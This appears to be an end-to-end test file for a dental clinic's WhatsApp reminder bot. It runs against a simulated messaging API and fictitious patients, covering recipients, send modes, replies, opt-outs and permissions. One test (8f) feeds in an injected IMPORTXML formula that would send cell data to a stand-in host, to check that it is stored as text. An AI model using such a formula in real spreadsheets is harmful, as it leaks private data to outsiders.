/* Chatbot de WhatsApp (16/12/2026): el proyecto del bot (chatbot/dist/bot-*.gs = código del panel + chatbot/bot.gs)
   con la planilla en memoria y WhatsApp SIMULADO (UrlFetchApp falso: nunca sale nada a la red).
   Quién recibe qué (citas de mañana, controles en su ventana, cumpleaños, uno por paciente), los modos
   (apagado / simulación / prueba / real), el tope, el horario, no repetir, la baja, las respuestas (confirma,
   reprograma, quiere agendar, estados de Meta), el secreto del relé, la clínica de cada botón, y lo que ve
   el panel (botVer / botCfg con permisos). Uso: PANEL=spa|cos node -r ./netguard.js e2e-bot.js */
const { gsServer } = require('./gsserver.js');
const path = require('path');
const SPA = process.env.PANEL === 'spa';
const CID = SPA ? 'spadental' : 'cosmetic';
const BOT = path.join(__dirname, '..', '..', 'chatbot', 'dist', SPA ? 'bot-spa.gs' : 'bot-cos.gs');
const PANEL_GS = path.join(__dirname, '..', '..', SPA ? 'google-apps-script-pacientes.gs' : 'cosmetic/google-apps-script-pacientes.gs');
let fallas = 0; const OK = (t, c, x) => { if (!c) fallas++; console.log((c ? 'PASS ' : 'FAIL ') + String(t).padEnd(72), x === undefined ? '' : JSON.stringify(x)); };

/* WhatsApp simulado */
const enviados = []; let nWa = 0, falla = false;
/* como Meta: cada plantilla con su cantidad exacta de variables y de botones (si no, error 132000) */
const PLANT = { recordatorio_cita: [4, 3], control_pendiente: [3, 2], propuesta_control: [5, 3], invitacion_limpieza: [4, 2], feliz_cumple: [2, 0] };
const malArmadas = [];
const UrlFetchApp = { fetch: (url, o) => { const b = JSON.parse(o.payload); enviados.push({ url, b, auth: o.headers.Authorization });
  if (b.type === 'template') { const pl = PLANT[b.template.name], cs = b.template.components || [];
    const nv = (cs.find(c => c.type === 'body') || { parameters: [] }).parameters.length, nb = cs.filter(c => c.type === 'button').length;
    if (pl && (nv !== pl[0] || nb !== pl[1])) { malArmadas.push(b.template.name + ' ' + nv + '/' + nb); return { getResponseCode: () => 400, getContentText: () => JSON.stringify({ error: { code: 132000, message: 'Number of parameters does not match' } }) }; } }
  if (falla) return { getResponseCode: () => 400, getContentText: () => JSON.stringify({ error: { message: 'Template name does not exist' } }) };
  return { getResponseCode: () => 200, getContentText: () => JSON.stringify({ messages: [{ id: 'wamid.' + (++nWa) }] }) }; } };
const triggers = [];
const ScriptApp = { getProjectTriggers: () => triggers.map(t => ({ getHandlerFunction: () => t.f })), deleteTrigger: () => { triggers.length = 0; },
  newTrigger: f => { const t = { f }; const enc = { timeBased: () => enc, everyDays: () => enc, everyHours: n => { t.cada = n; return enc; }, atHour: h => { t.h = h; return enc; }, inTimezone: z => { t.z = z; return enc; }, create: () => { triggers.push(t); } }; return enc; } };
const s = gsServer(BOT, { UrlFetchApp, ScriptApp });
let ahora = '2026-12-16T13:00:00Z';   // 9:00 en Bolivia
const RealDate = Date;
s.ctx.Date = class extends RealDate { constructor(...a) { super(...(a.length ? a : [ahora])); } static now() { return new RealDate(ahora).valueOf(); } };
const P = s.ctx.PropertiesService.getScriptProperties();
P.setProperty('WA_TOKEN', 'token-ficticio'); P.setProperty('WA_PHONE_ID', '111'); P.setProperty('WA_RELAY_SECRET', 'secreto-ficticio');
const adm = { rol: 'admin', prof: '' };
const sv = r => s.ctx.doSave(Object.assign({ clinicaId: CID, hora: '10:00', profesional: 'Dra. Mirna', tipo: 'Recurrente', canal: 'Facebook', servicios: [], total: 0, acuenta: 0, saldo: 0, pagos: [], cobrosPosteriores: [], cobroInicialFechado: true }, r), null, adm);
const srv = n => [{ nom: n, cant: 1, precio: 100 }];
/* datos ficticios */
sv({ id: 'c1', fecha: '2026-12-17', hora: '15:30', paciente: 'ANA CITA MAÑANA', celular: '70011111', estado: 'Agendada', profesional: 'Dra. Shirley' });
sv({ id: 'c2', fecha: '2026-12-17', paciente: 'Beto Sin Celular', celular: '', estado: 'Agendada' });
sv({ id: 'c3', fecha: '2026-12-18', paciente: 'Carla Pasado Mañana', celular: '70033333', estado: 'Agendada' });
sv({ id: 'c4', fecha: '2026-12-17', paciente: 'Dora Por Definir', celular: '70044444', estado: 'Agendada', profesional: 'Por definir', hora: '' });
sv({ id: 'l1', fecha: '2026-06-10', paciente: 'Elena Limpieza', celular: '70055555', estado: 'Atendido', servicios: srv('Limpieza dental') });
sv({ id: 'l2', fecha: '2025-01-10', paciente: 'Fito Limpieza Vieja', celular: '70066666', estado: 'Atendido', servicios: srv('Limpieza dental') });
sv({ id: 'l3', fecha: '2026-06-10', paciente: 'Gina Con Cita', celular: '70077777', estado: 'Atendido', servicios: srv('Limpieza dental') });
sv({ id: 'l3c', fecha: '2026-12-28', paciente: 'Gina Con Cita', celular: '70077777', estado: 'Agendada' });
sv({ id: 'b1', fecha: '2025-12-10', paciente: 'Hugo Blanqueamiento', celular: '+591 70088888', estado: 'Atendido', servicios: srv('Blanqueamiento láser') });
sv({ id: 'o1', fecha: '2026-11-10', paciente: 'Ivo Ortodoncia', celular: '70099999', estado: 'Atendido', servicios: srv('Ortodoncia · mensualidad') });
sv({ id: 'k1', fecha: '2026-03-01', paciente: 'Juana Cumple', celular: '71011111', estado: 'Atendido', servicios: srv('Consulta / Valoración') });
sv({ id: 'k2', fecha: '2026-03-01', paciente: 'ANA CITA MAÑANA', celular: '70011111', estado: 'Atendido', servicios: srv('Consulta / Valoración') });
s.ctx.getSheetPac().appendRow(s.ctx.filaDePaciente({ nombre: 'Juana Cumple', nac: '1990-12-16', med: {}, planes: [] }));
s.ctx.getSheetPac().appendRow(s.ctx.filaDePaciente({ nombre: 'ANA CITA MAÑANA', nac: '1985-12-16', med: {}, planes: [] }));
const bandeja = () => s.ctx.botFilasWa();
const lista = () => JSON.parse(JSON.stringify(s.ctx.doList(adm).registros));
const cand = () => s.ctx.botCandidatos('2026-12-16', s.ctx.botCfgLeer());
const setCfg = c => s.ctx.doBotCfg(c, adm);

/* 1 · quién recibe qué */
const C = cand(), por = t => C.filter(c => c.tipo === t).map(c => c.paciente).sort();
OK('1 citas de mañana: Ana y Dora (Beto sin celular y Carla pasado mañana no)', JSON.stringify(por('cita')) === JSON.stringify(['ANA CITA MAÑANA', 'Dora Por Definir']), por('cita'));
OK('1 controles: Elena (limpieza) y Hugo (blanqueamiento); no Fito (muy vieja), no Gina (tiene cita), no Ivo (orto apagado)', JSON.stringify(por('control')) === JSON.stringify(['Elena Limpieza', 'Hugo Blanqueamiento']), por('control'));
OK('1 cumpleaños: Juana (Ana también cumple pero ya recibe la de la cita: uno por día)', JSON.stringify(por('cumple')) === JSON.stringify(['Juana Cumple']), por('cumple'));
const ana = C.find(c => c.citaId === 'c1'), dora = C.find(c => c.citaId === 'c4'), hugo = C.find(c => c.paciente === 'Hugo Blanqueamiento');
OK('1 la cita de Ana: «Ana», clínica, «jueves 17/12», 15:30 (sin doctora) y tres botones', ana && JSON.stringify(ana.vars.slice(0, 1).concat(ana.vars.slice(2))) === JSON.stringify(['Ana', 'jueves 17/12', '15:30 h']) && ana.botones.join() === 'CONF|c1,REPRO|c1,RECEP|cita|c1' && ana.tel === '59170011111', ana);
OK('1 Dora sin hora: «a confirmar» (Meta no acepta vacíos)', dora && dora.vars[3] === 'a confirmar' && dora.vars.length === 4);
OK('1 el celular «+591 70088888» queda 59170088888 (el control ya no dice la fecha de la última)', hugo && hugo.tel === '59170088888' && hugo.vars[2] === 'sesión de blanqueamiento' && hugo.vars.length === 3, hugo);

/* 2 · apagado: nada */
let r = s.ctx.botCorrer({});
OK('2 apagado (lo que viene de fábrica): no manda ni anota', r.nota === 'apagado' && enviados.length === 0 && bandeja().length === 0, r);
/* 3 · simulación */
OK('3 la doctora no puede configurar el bot', s.ctx.doBotCfg({ modo: 'real' }, { rol: 'doctora', prof: 'Dra. Mirna' }).error === 'sin_permiso');
OK('3 un modo inventado se rechaza; prueba sin número también', setCfg({ modo: 'todo' }).error === 'modo_invalido' && setCfg({ modo: 'prueba' }).error === 'falta_numero_prueba');
setCfg({ modo: 'simulacion' }); r = s.ctx.botCorrer({});
OK('3 simulación: anota los 5, no manda nada', r.simulados === 5 && enviados.length === 0 && bandeja().filter(f => f.estado === 'simulado').length === 5, r);
r = s.ctx.botCorrer({});
OK('3 correrlo otra vez el mismo día no repite las filas', bandeja().filter(f => f.estado === 'simulado').length === 5 && enviados.length === 0);
/* 4 · prueba: todo a tu número, como mucho 5, botones marcados PRUEBA */
OK('4 número de prueba mal escrito se rechaza', setCfg({ numeroPrueba: '123' }).error === 'numero_invalido');
setCfg({ modo: 'prueba', numeroPrueba: '76543210' }); r = s.ctx.botCorrer({});
OK('4 prueba: 5 mensajes, todos a 59176543210, ninguno a un paciente', r.enviados === 5 && enviados.length === 5 && enviados.every(e => e.b.to === '59176543210'), enviados.map(e => e.b.to));
const e0 = enviados.find(e => e.b.template.name === 'recordatorio_cita');
OK('4 la plantilla, el idioma, el token y los botones «PRUEBA:' + CID + ':CONF|…»', e0 && e0.url === 'https://graph.facebook.com/v21.0/111/messages' && e0.auth === 'Bearer token-ficticio' && e0.b.template.language.code === 'es' &&
  e0.b.template.components[1].parameters[0].payload === 'PRUEBA:' + CID + ':CONF|c1', e0 && e0.b.template.components);
OK('4 en prueba la cita NO queda «avisada»', !lista().find(x => x.id === 'c1').avisadaWa);
const hojaAt = () => { const h = s.ctx.getSheet(); return JSON.stringify(h.getRange(1, 1, h.getLastRow(), s.ctx.COLS.length).getValues()); };
const antesReal = hojaAt();
/* 5 · real */
enviados.length = 0; setCfg({ modo: 'real' }); r = s.ctx.botCorrer({});
OK('5 real: 5 enviados, cada uno a su paciente', r.enviados === 5 && enviados.map(e => e.b.to).sort().join() === ['59170011111', '59170044444', '59170055555', '59170088888', '59171011111'].sort().join(), enviados.map(e => e.b.to));
const c1 = lista().find(x => x.id === 'c1');
OK('5 la cita de Ana queda «avisada por WhatsApp» en el panel, sin tocar su plata ni lo que marcó recepción', !c1.contactado && !!c1.avisadaWa && c1.acuenta === 0 && c1.estado === 'Agendada', c1);
const cum = enviados.find(e => e.b.template.name === 'feliz_cumple'), ctl = enviados.find(e => e.b.template.name === 'propuesta_control');
OK('5 el cumpleaños sin botones; limpieza/blanqueamiento proponen día y hora («Sí, me sirve / Otro horario / Ahora no»)', cum && cum.b.template.components.length === 1 && ctl && ctl.b.template.components.length === 4 && /^(spadental|cosmetic):SI\|/.test(ctl.b.template.components[1].parameters[0].payload), ctl && ctl.b.template.components);
OK('5 mandar NO escribe en la hoja de atenciones', hojaAt() === antesReal);
enviados.length = 0; r = s.ctx.botCorrer({});
OK('5 otra corrida el mismo día: no repite a nadie', r.enviados === 0 && enviados.length === 0, r);
sv({ id: 'jc', fecha: '2026-12-17', hora: '17:00', paciente: 'Juana Cumple', celular: '71011111', estado: 'Agendada' });
OK('5b a Juana ya le llegó el cumpleaños hoy: la cita que agendaron a la tarde NO le llega el mismo día', !s.ctx.botCandidatos('2026-12-16', s.ctx.botCfgLeer()).some(c => c.citaId === 'jc'));
/* 6 · horario y tope */
ahora = '2026-12-17T01:30:00Z'; r = s.ctx.botCorrer({});   // 21:30 en Bolivia
OK('6 de noche (21:30) no manda', r.nota === 'fuera de horario' && enviados.length === 0);
ahora = '2026-12-17T13:00:00Z';
sv({ id: 'x1', fecha: '2026-12-18', paciente: 'Kiko Uno', celular: '72011111', estado: 'Agendada' });
sv({ id: 'x2', fecha: '2026-12-18', paciente: 'Lola Dos', celular: '72022222', estado: 'Agendada' });
sv({ id: 'x3', fecha: '2026-12-18', paciente: 'Memo Tres', celular: '72033333', estado: 'Agendada' });
setCfg({ tope: 2 }); r = s.ctx.botCorrer({});
OK('6 con tope 2: manda 2 y deja el resto', r.enviados === 2 && r.omitidos >= 2, r);
/* 7 · un error de Meta queda anotado y no corta */
falla = true; enviados.length = 0; setCfg({ tope: 60 }); r = s.ctx.botCorrer({}); falla = false;
OK('7 si Meta rechaza, queda «error» con el motivo y se puede reintentar al otro día', r.errores >= 1 && bandeja().some(f => f.estado === 'error' && /Template name does not exist/.test(f.detalle)), r);

const antesResp = hojaAt();
/* 8 · las respuestas (vienen del relé) */
const filaAna = bandeja().find(f => f.clave === 'cita|c1|2026-12-17' && f.estado === 'enviado');
const entra = (msgs, statuses, secreto) => JSON.parse(s.ctx.doPost({ postData: { contents: JSON.stringify({ action: 'waEntrante', secreto: secreto === undefined ? 'secreto-ficticio' : secreto,
  meta: { entry: [{ changes: [{ value: { metadata: { phone_number_id: '111' }, messages: msgs || [], statuses: statuses || [] } }] }] } }) } }).t);
OK('8 sin el secreto del relé no entra nada', entra([{ from: '59170011111', id: 'in0', type: 'button', button: { payload: CID + ':CONF|c1' } }], [], 'otro').error === 'secreto');
OK('8 el proyecto del bot no atiende al panel', JSON.parse(s.ctx.doPost({ postData: { contents: JSON.stringify({ action: 'list' }) } }).t).error === 'solo_bot');
enviados.length = 0;
let x = entra([{ from: '59170011111', id: 'in1', type: 'button', context: { id: filaAna.wamid }, button: { payload: CID + ':CONF|c1', text: 'Confirmo' } }], [{ id: filaAna.wamid, status: 'read' }]);
const c1b = lista().find(q => q.id === 'c1');
OK('8 «Confirmo»: la cita queda confirmada en el panel y la fila «Confirmó ✅»', x.ok && !!c1b.confirmadaWa && bandeja().find(f => f.fila === filaAna.fila).respuesta === 'Confirmó ✅' && bandeja().find(f => f.fila === filaAna.fila).estado === 'respondido', x);
OK('8 …y le contesta «¡Gracias Ana! Su cita queda confirmada»', enviados.some(e => e.b.type === 'text' && e.b.to === '59170011111' && /Gracias Ana! Su cita queda confirmada/.test(e.b.text.body)));
const filaDora = bandeja().find(f => f.clave === 'cita|c4|2026-12-17' && f.estado === 'enviado');
x = entra([{ from: '59170044444', id: 'in2', type: 'button', context: { id: filaDora.wamid }, button: { payload: CID + ':REPRO|c4' } }]);
OK('8 «Reprogramar»: la cita queda marcada para que recepción la llame', !!lista().find(q => q.id === 'c4').reprogramarWa && /Pidió reprogramar/.test(bandeja().find(f => f.fila === filaDora.fila).respuesta));
const filaElena = bandeja().find(f => f.paciente === 'Elena Limpieza' && f.estado === 'enviado');
x = entra([{ from: '59170055555', id: 'in3', type: 'button', context: { id: filaElena.wamid }, button: { payload: CID + ':AGENDA|elena limpieza|limpieza' } }]);
OK('8 «Quiero agendar» en un control: queda anotado para recepción', /Quiere agendar/.test(bandeja().find(f => f.fila === filaElena.fila).respuesta));
x = entra([{ from: '59170044444', id: 'in4', type: 'button', button: { payload: (CID === 'spadental' ? 'cosmetic' : 'spadental') + ':CONF|c4' } }]);
OK('8 un botón de la OTRA clínica (número compartido) no toca esta', !lista().find(q => q.id === 'c4').confirmadaWa);
x = entra([{ from: '59170011111', id: 'in5', type: 'button', button: { payload: 'PRUEBA:' + CID + ':CONF|c3' } }]);
OK('8 un «Confirmo» de una prueba no confirma la cita real', !lista().find(q => q.id === 'c3').confirmadaWa);
x = entra([], [{ id: filaElena.wamid, status: 'delivered' }]);
OK('8 un estado de Meta no pisa una respuesta', bandeja().find(f => f.fila === filaElena.fila).estado === 'respondido');
const filaHugo = bandeja().find(f => f.paciente === 'Hugo Blanqueamiento' && f.estado === 'enviado');
function filaHugo0() { return filaHugo.wamid; }
entra([], [{ id: filaHugo.wamid, status: 'read' }]);
OK('8 «leído» queda en la bandeja', bandeja().find(f => f.fila === filaHugo.fila).estado === 'leido');
OK('8b confirmar / reprogramar / quiero agendar NO escriben en la hoja de atenciones', hojaAt() === antesResp);
/* 8c · Meta tardó y no se sabe si salió: queda «enviando» y no se repite */
sv({ id: 'z1', fecha: '2026-12-18', hora: '12:00', paciente: 'Pía Meta Lenta', celular: '73011111', estado: 'Agendada' });
const fetchReal = UrlFetchApp.fetch; UrlFetchApp.fetch = () => { throw new Error('Timeout'); };
r = s.ctx.botCorrer({}); UrlFetchApp.fetch = fetchReal;
const filaPia = bandeja().find(f => f.clave === 'cita|z1|2026-12-18');
OK('8c si Meta no contesta, la fila queda «enviando» con el motivo', filaPia && filaPia.estado === 'enviando' && /Timeout/.test(filaPia.detalle), filaPia);
enviados.length = 0; ahora = '2026-12-17T15:00:00Z'; s.ctx.botCorrer({});
OK('8c y en la hora siguiente NO se le vuelve a mandar', !enviados.some(e => e.b.to === '59173011111'));
OK('8c para el panel NO cuenta como avisada (no se sabe si llegó)', !lista().find(q => q.id === 'z1').avisadaWa);
/* 8d · tocó «Confirmo» de una cita que recepción ya movió */
const filaPiaId = filaPia.wamid;
s.ctx.botResponderFila(filaPia.fila, null, 'enviado'); s.ctx.botHojaWa().getRange(filaPia.fila, 10, 1, 1).setValues([['wamid.pia']]);
sv(Object.assign({}, lista().find(q => q.id === 'z1'), { fecha: '2026-12-22' }));
enviados.length = 0;
entra([{ from: '59173011111', id: 'in20', type: 'button', context: { id: 'wamid.pia' }, button: { payload: CID + ':CONF|z1' } }]);
const z1 = lista().find(q => q.id === 'z1');
OK('8d la cita movida al 22/12 NO queda confirmada y se le dice que recepción le escribe', !z1.confirmadaWa && enviados.some(e => /Esa cita ya cambió/.test((e.b.text || {}).body || '')), z1.confirmadaWa);
OK('8d …y en la bandeja queda que tocó Confirmo con la cita cambiada', /ya había cambiado/.test(bandeja().find(f => f.fila === filaPia.fila).respuesta));
/* 8e · el mismo aviso de Meta dos veces */
enviados.length = 0;
entra([{ from: '59170033333', id: 'dup1', type: 'text', text: { body: 'hola' } }]); entra([{ from: '59170033333', id: 'dup1', type: 'text', text: { body: 'hola' } }]);
OK('8e el mismo mensaje repetido por Meta se procesa una sola vez', bandeja().filter(f => f.clave === 'msj|dup1').length <= 1);
/* 8f · fórmulas: lo que escribe un desconocido entra como texto */
entra([{ from: '59170033333', id: 'f1', context: { id: filaHugo0() }, type: 'text', text: { body: '=IMPORTXML("https://x.example/?q="&A1,"//a")' } }]);
const hw = s.ctx.botHojaWa(); const ff = hw.getRange(1, 1, hw.getLastRow(), 13).getValues().find(f => /IMPORTXML/.test(String(f[12])));
OK('8f un mensaje «=IMPORTXML(…)» se guarda como texto, no como fórmula', ff && /^'=/.test(String(ff[12])), ff && ff[12]);
/* 9 · baja */
enviados.length = 0;
entra([{ from: '59170088888', id: 'in6', type: 'text', context: { id: filaHugo.wamid }, text: { body: 'BAJA' } }]);
OK('9 «BAJA»: queda en la lista y se le confirma', s.ctx.botCfgLeer().bajas.indexOf('59170088888') >= 0 && enviados.some(e => /no le enviaremos más/.test((e.b.text || {}).body || '')));
sv({ id: 'b2', fecha: '2026-12-18', paciente: 'Hugo Blanqueamiento', celular: '70088888', estado: 'Agendada' });
OK('9 con la baja, Hugo ya no aparece aunque tenga una cita', !s.ctx.botCandidatos('2026-12-17', s.ctx.botCfgLeer()).some(c => c.tel === '59170088888'));
entra([{ from: '59172022222', id: 'in30', type: 'text', text: { body: 'quiero darme de baja por favor' } }]);
OK('9 «quiero darme de baja» también vale, aunque no sea respuesta a un mensaje y la clínica no sea la principal', s.ctx.botCfgLeer().bajas.indexOf('59172022222') >= 0);
OK('9 «me bajó la presión» NO es una baja', (entra([{ from: '59172033333', id: 'in31', type: 'text', text: { body: 'me bajó la presión' } }]), s.ctx.botCfgLeer().bajas.indexOf('59172033333') < 0));
['estoy de baja médica', 'tengo la presión baja', 'el precio baja?'].forEach((t, i) => entra([{ from: '5917204000' + i, id: 'nb' + i, type: 'text', text: { body: t } }]));
OK('9 «estoy de baja médica», «tengo la presión baja», «el precio baja?» NO son bajas', [0, 1, 2].every(i => s.ctx.botCfgLeer().bajas.indexOf('5917204000' + i) < 0));
['STOP', 'No me escriban más, gracias', 'Hola, quiero darme de baja.'].forEach((t, i) => entra([{ from: '5917205000' + i, id: 'sb' + i, type: 'text', text: { body: t } }]));
OK('9 «STOP», «No me escriban más, gracias», «Hola, quiero darme de baja.» SÍ son bajas', [0, 1, 2].every(i => s.ctx.botCfgLeer().bajas.indexOf('5917205000' + i) >= 0));
/* 10 · texto suelto: sin principal no contesta; con principal, una vez por día */
enviados.length = 0;
entra([{ from: '59179999999', id: 'in7', type: 'text', text: { body: 'hola, cuánto cuesta un implante?' } }]);
OK('10 texto suelto sin «principal»: no lo toma esta clínica', enviados.length === 0);
P.setProperty('WA_PRINCIPAL', 'si');
entra([{ from: '59179999999', id: 'in8', type: 'text', text: { body: 'hola?' } }]); entra([{ from: '59179999999', id: 'in9', type: 'text', text: { body: 'hola??' } }]);
OK('10 con «principal»: queda anotado para recepción y contesta UNA vez adónde escribir', bandeja().filter(f => f.tipo === 'mensaje' && f.tel === '59179999999').length === 2 && enviados.filter(e => /solo para recordatorios/.test((e.b.text || {}).body || '')).length === 1);
setCfg({ modo: 'apagado' }); enviados.length = 0;
entra([{ from: '59179999998', id: 'in40', type: 'text', text: { body: 'hola' } }]);
entra([{ from: '59170011111', id: 'in41', type: 'button', button: { payload: CID + ':CONF|c1' } }]);
OK('10 apagado: anota lo que llega pero no le contesta a nadie', enviados.length === 0 && bandeja().some(f => f.clave === 'msj|in40'));
setCfg({ modo: 'real' });
/* 10b · el bot usa los Ajustes que le copia el panel (nombre de la clínica, meses de limpieza) */
const cbx = s.ctx.botCfgLeer(); cbx.panel = { clinica: 'Clínica Ficticia', ctrlLimpiezaMeses: 6, ctrlOrtoDias: 30 }; s.ctx.botCfgEscribir(cbx);
sv({ id: 'w1', fecha: '2026-12-18', paciente: 'Rita Nombre Clinica', celular: '73022222', estado: 'Agendada' });
OK('10b el mensaje lleva el nombre de la clínica que está en Ajustes del panel', (s.ctx.botCandidatos('2026-12-17', s.ctx.botCfgLeer()).find(c => c.citaId === 'w1') || { vars: [] }).vars[1] === 'Clínica Ficticia');
/* 11 · instalar (sin SHEET_ID no toca nada: si no, el panel crea una planilla nueva y vacía) */
s.ctx.instalarBot();
OK('11 sin la propiedad SHEET_ID, instalarBot no instala nada', triggers.length === 0, triggers);
P.setProperty('SHEET_ID', 'planilla-ficticia');
s.ctx.instalarBot();
OK('11 instalarBot crea UN activador, cada hora', triggers.length === 1 && triggers[0].f === 'botDiario' && triggers[0].cada === 1, triggers);
s.ctx.instalarBot();
OK('11 instalarlo de nuevo no duplica el activador', triggers.length === 1);
/* 11b · cada hora: antes de la hora elegida no hace nada; después, no repite ni pasa el tope del día */
ahora = '2026-12-18T12:30:00Z';   // 8:30 en Bolivia, la hora elegida es 9
sv({ id: 'y0', fecha: '2026-12-19', hora: '10:00', paciente: 'Olga Cita Sábado', celular: '72055555', estado: 'Agendada' });
setCfg({ modo: 'prueba', hora: 9 }); enviados.length = 0;
OK('11b a las 8:30 (antes de las 9) no hace nada', /todavía no/.test(s.ctx.botDiario().nota || '') && enviados.length === 0);
ahora = '2026-12-18T13:05:00Z'; r = s.ctx.botDiario();
const n1 = enviados.length;
ahora = '2026-12-18T14:05:00Z'; r = s.ctx.botDiario();
OK('11b en prueba: a las 9 manda (≤5) y a las 10 no repite lo mismo', n1 >= 1 && n1 <= 5 && enviados.length === n1, [n1, enviados.length]);
sv({ id: 'y1', fecha: '2026-12-19', hora: '16:00', paciente: 'Nina Agendada Tarde', celular: '72044444', estado: 'Agendada' });
ahora = '2026-12-18T19:05:00Z'; r = s.ctx.botDiario();   // 15:05
OK('11b una cita para mañana agendada a la tarde: sale en la hora siguiente (si no se llegó al tope de prueba)', n1 < 5 ? enviados.length === n1 + 1 : enviados.length === n1, [n1, enviados.length]);
setCfg({ modo: 'real', tope: 1 }); enviados.length = 0;
ahora = '2026-12-18T20:05:00Z'; s.ctx.botDiario(); ahora = '2026-12-18T21:05:00Z'; s.ctx.botDiario();
OK('11b el tope es por DÍA: con tope 1, dos corridas mandan 1', enviados.length === 1, enviados.length);
setCfg({ tope: 60 });
/* 11c · prueba: solo le contesta a TU número; lo que contesta queda en la bandeja (tipo «salida») sin cambiar quién recibe qué */
['si', 'sí', 'Si', 'SI', ' Sí '].forEach(v => { P.setProperty('WA_PRINCIPAL', v); OK('11c WA_PRINCIPAL «' + v + '» vale', s.ctx.botPrincipal() === true); });
P.setProperty('WA_PRINCIPAL', 'no'); OK('11c WA_PRINCIPAL «no» no vale', s.ctx.botPrincipal() === false);
P.setProperty('WA_PRINCIPAL', 'Sí');
setCfg({ modo: 'prueba' }); enviados.length = 0;
entra([{ from: '59178888801', id: 'pq1', type: 'text', text: { body: 'Hola' } }]);
OK('11c en prueba, a un desconocido NO le contesta (pero queda anotado)', enviados.length === 0 && bandeja().some(f => f.clave === 'msj|pq1') && !bandeja().some(f => f.tipo === 'salida' && f.tel === '59178888801'));
entra([{ from: '59176543210', id: 'pq2', type: 'text', text: { body: 'Hola' } }]);
const sal1 = bandeja().filter(f => f.tipo === 'salida' && f.tel === '59176543210');
OK('11c en prueba, a TU número sí le contesta, y la respuesta queda en la bandeja', enviados.length === 1 && enviados[0].b.to === '59176543210' && sal1.length === 1 && sal1[0].estado === 'bot' && sal1[0].modo === 'prueba' && /solo para recordatorios/.test(sal1[0].detalle) && !sal1[0].wamid, sal1);
setCfg({ modo: 'real' }); enviados.length = 0;
sv({ id: 'zs1', fecha: '2026-06-12', paciente: 'Zoe Salida Control', celular: '73099999', estado: 'Atendido', servicios: srv('Limpieza dental') });
const zoeAntes = s.ctx.botCandidatos('2026-12-18', s.ctx.botCfgLeer()).some(c => c.paciente === 'Zoe Salida Control' && c.tipo === 'control');
entra([{ from: '59173099999', id: 'pq3', type: 'text', text: { body: 'hola, una consulta' } }]);
const salZ = bandeja().filter(f => f.tipo === 'salida' && f.tel === '59173099999');
OK('11c encendido: le contesta y anota la respuesta (sin id de Meta: entregado/leído no la tocan)', enviados.length === 1 && salZ.length === 1 && salZ[0].modo === 'real' && salZ[0].estado === 'bot' && !salZ[0].wamid, salZ);
OK('11c la respuesta del bot NO cuenta como «el mensaje del día»: Zoe sigue recibiendo su control', zoeAntes && s.ctx.botCandidatos('2026-12-18', s.ctx.botCfgLeer()).some(c => c.paciente === 'Zoe Salida Control' && c.tipo === 'control'), zoeAntes);
const pendZ = s.ctx.botMarcarLista(lista()).filter(p => p.tel === '59173099999');
OK('11c «Por responder»: solo lo que escribió Zoe (la respuesta del bot no aparece)', pendZ.length === 1 && pendZ[0].tipo === 'mensaje' && pendZ[0].texto === 'hola, una consulta', pendZ);
/* probarBot: su recordatorio queda en la bandeja y «Confirmo» desde tu número lo marca */
setCfg({ modo: 'prueba' }); enviados.length = 0;
s.ctx.probarBot();
const pb = bandeja().filter(f => /^cita\|prueba\|/.test(f.clave)).pop();
OK('11c probarBot manda a tu número y deja su fila en la bandeja', enviados.length === 1 && enviados[0].b.to === '59176543210' && pb && pb.estado === 'prueba' && pb.modo === 'prueba' && pb.tel === '59176543210' && pb.wamid === 'wamid.' + nWa, pb);
entra([{ from: '59176543210', id: 'pq5', type: 'button', context: { id: pb.wamid }, button: { payload: 'PRUEBA:' + CID + ':CONF|prueba' } }]);
OK('11c tocar «Confirmo» en la prueba la marca «Confirmó ✅» (y el bot te contesta)', /^Confirmó/.test(bandeja().find(f => f.fila === pb.fila).respuesta) && enviados.length === 2, bandeja().find(f => f.fila === pb.fila));
setCfg({ modo: 'real' });
const fallaAntes = falla; falla = true;
entra([{ from: '59173099998', id: 'pq4', type: 'text', text: { body: 'hola' } }]);
falla = fallaAntes;
const salE = bandeja().filter(f => f.tipo === 'salida' && f.tel === '59173099998');
OK('11c si la respuesta no sale, queda «error» con el motivo', salE.length === 1 && salE[0].estado === 'error' && /^no salió/.test(salE[0].detalle), salE);

/* 12 · lo que ve el panel (el Apps Script del panel, sin permisos nuevos) */
const pg = gsServer(PANEL_GS); pg.ctx.Date = s.ctx.Date;
const pv = pg.ctx.doBotVer(adm), pd = pg.ctx.doBotVer({ rol: 'doctora', prof: 'Dra. Mirna' }), pe = pg.ctx.doBotVer({ rol: 'equipo', prof: '' });
OK('12 panel: la dueña y recepción ven el bot (modo apagado de fábrica); la doctora no', pv.ok && pv.bot.modo === 'apagado' && pe.ok && pd.error === 'sin_permiso', pv.bot);
OK('12 panel: recepción no puede cambiar el modo', pg.ctx.doBotCfg({ modo: 'real' }, { rol: 'equipo', prof: '' }).error === 'sin_permiso');
OK('12 panel: la vista no trae el token ni la lista de bajas', !JSON.stringify(pv).includes('token-ficticio') && !('bajas' in pv.bot));
const cfgP = pg.ctx.leerCfg() || {}; cfgP.clinica = 'Nombre De Ajustes'; cfgP.ctrlLimpiezaMeses = 4; pg.ctx.escribirCfg(cfgP);
pg.ctx.doBotVer(adm);
OK('12 al abrir el chatbot, el panel deja en «_Bot» los Ajustes que el bot necesita', (pg.ctx.botCfgLeer().panel.clinica === 'Nombre De Ajustes' && pg.ctx.botCfgLeer().panel.ctrlLimpiezaMeses === 4), pg.ctx.botCfgLeer().panel);
OK('12 el panel no escribe en la bandeja «_WhatsApp» (es solo del bot)', pg.ctx.botFilasWa().length === 0);
const srcPanel = require('fs').readFileSync(PANEL_GS, 'utf8');
OK('12 el Apps Script del panel NO usa UrlFetchApp ni ScriptApp (no pide permisos nuevos)', !/UrlFetchApp|ScriptApp/.test(srcPanel));
/* 13 · caries → invitación a la limpieza (servidor nuevo, datos ficticios) */
const s3 = gsServer(BOT, { UrlFetchApp, ScriptApp }); s3.ctx.Date = s.ctx.Date;
const sv3 = r => s3.ctx.doSave(Object.assign({ clinicaId: CID, hora: '10:00', profesional: 'Dra. Mirna', tipo: 'Recurrente', canal: 'Facebook', servicios: [], total: 0, acuenta: 0, saldo: 0, pagos: [], cobrosPosteriores: [], cobroInicialFechado: true }, r), null, adm);
sv3({ id: 'r1', fecha: '2026-06-10', paciente: 'Kiko Caries', celular: '72011111', estado: 'Atendido', servicios: srv('Restauración de carie') });
sv3({ id: 'r2', fecha: '2026-06-12', paciente: 'Lola Restauracion', celular: '72022222', estado: 'Atendido', servicios: srv('Restauración') });
